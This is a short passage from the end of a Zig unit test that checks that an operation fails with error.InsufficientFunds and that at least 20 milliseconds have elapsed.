    try testing.expectEqual(@as(?anyerror, error.InsufficientFunds), e);
    try testing.expect(ms >= 20);
}
